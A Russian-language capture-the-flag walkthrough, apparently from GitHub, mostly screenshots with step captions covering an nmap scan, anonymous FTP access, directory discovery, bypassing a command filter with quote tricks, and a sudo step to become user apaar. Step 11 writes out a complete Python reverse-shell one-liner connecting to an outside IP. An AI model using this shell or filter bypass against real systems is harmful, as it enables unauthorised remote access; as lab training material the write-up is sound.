<img width="1594" height="258" alt="1" src="https://github.com/user-attachments/assets/2edc0daf-2a71-418b-ad5f-b7731a3ab645" />

1. Сканирование nmap

<img width="851" height="597" alt="1" src="https://github.com/user-attachments/assets/8e66f3f8-66b4-4012-aa4f-533426dc7f37" />

2. Смотрю что на 80 порту

<img width="1347" height="432" alt="1" src="https://github.com/user-attachments/assets/c49c2fdd-5089-478e-af01-82fdf3885fe0" />

3. Видно что имеется доступ по ftp как Anonymous и есть файл note.txt доступный для чтения

<img width="562" height="56" alt="1" src="https://github.com/user-attachments/assets/b854a2f3-5831-4d9d-966e-d2adede1b3f6" />

4. Подключаюсь по ftp и скачиваю файл nоte.txt себе на машину

<img width="566" height="399" alt="1" src="https://github.com/user-attachments/assets/1f5c8a38-2ce8-448c-915c-c2f9649dee86" />

<img width="778" height="62" alt="1" src="https://github.com/user-attachments/assets/daa12f12-4917-4346-9174-7d597db58393" />

5. Ищу директории

<img width="1015" height="538" alt="1" src="https://github.com/user-attachments/assets/330fa8ba-28e8-4ae9-83b1-1f17b184e761" />

6. Находится директория secret 
<img width="336" height="70" alt="1" src="https://github.com/user-attachments/assets/cbbca934-87bf-4419-ab01-5f8b0019e4b4" />

7. Пробую выполнить команду ls -la

<img width="1510" height="459" alt="1" src="https://github.com/user-attachments/assets/094201b6-deaf-4e49-b049-ab1291e7b1eb" />

8. Пробую изменить команду и ввожу l's'
9. Команда выполняется, пробую с помощью команды which python3 понять стоит ли пайтон, но не могу пройти фильтрацию
10. После нескольких неудачных попыток выполнилась команда /usr/bin/python -V и я вижу что пайтон стоит
11. Поднимаю у себя на машине слушатель и закидывай реверс шелл на пайтоне в строкуу ввода команды, такого типа
/usr/bin/python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("10.23.170.65",1234));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("sh")'
12. Команда сработала проверяю кто я 
<img width="561" height="177" alt="1" src="https://github.com/user-attachments/assets/67dcdc9a-b246-44dc-9e7b-b404f656b7c5" />
13. Проверяю что я могу делать от рута и вижу что могу запускать скрипт от имени пользователя apaar, что и делаю и во второй строке закидываю команду /bin/bash и получаю пользователя aparr

<img width="730" height="130" alt="1" src="https://github.com/user-attachments/assets/f27a6fa3-062a-43a6-9447-87e5583bc465" />
<img width="630" height="198" alt="1" src="https://github.com/user-attachments/assets/e160c0d2-ba45-49ef-9333-1a7a463282eb" />



 

